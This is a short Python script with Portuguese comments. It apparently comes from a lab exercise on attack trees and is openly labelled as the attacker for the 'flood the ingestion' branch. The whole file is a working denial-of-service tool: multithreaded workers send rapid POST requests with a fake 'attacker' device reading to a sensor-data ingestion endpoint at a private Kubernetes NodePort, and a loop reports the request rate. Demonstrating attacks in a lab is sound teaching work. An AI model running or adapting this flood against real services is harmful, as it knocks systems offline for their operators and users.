"""
Atacante (secção 3): inunda a ingestion com pedidos, muito acima do ritmo
normal do sensor (1 pedido / 5s). Demonstra o ramo 'Inundar a ingestion' da ADTree.

Uso:
    python3 attacker.py                 # ataque padrão (8 threads)
    python3 attacker.py 20              # 20 threads (mais agressivo)

Parar: Ctrl+C
"""
import sys
import threading
import time

import requests

TARGET = "http://10.255.255.42:30001/ingest"   # NodePort da ingestion no k3s-master
THREADS = int(sys.argv[1]) if len(sys.argv) > 1 else 8

sent = 0
errors = 0
lock = threading.Lock()
stop = False


def flood():
    global sent, errors
    payload = {"device_id": "attacker", "temperature": 25.0}
    sess = requests.Session()          # reutiliza a ligação TCP -> muito mais rápido
    while not stop:
        try:
            sess.post(TARGET, json=payload, timeout=2)
            with lock:
                sent += 1
        except requests.RequestException:
            with lock:
                errors += 1


if __name__ == "__main__":
    print(f"A inundar {TARGET} com {THREADS} threads. Ctrl+C para parar.")
    workers = [threading.Thread(target=flood, daemon=True) for _ in range(THREADS)]
    for w in workers:
        w.start()

    try:
        last = 0
        while True:
            time.sleep(2)
            with lock:
                total, err = sent, errors
            rate = (total - last) / 2
            last = total
            print(f"enviados={total}  erros={err}  ~{rate:.0f} req/s")
    except KeyboardInterrupt:
        stop = True
        print(f"\nParado. Total enviados: {sent}, erros: {errors}")
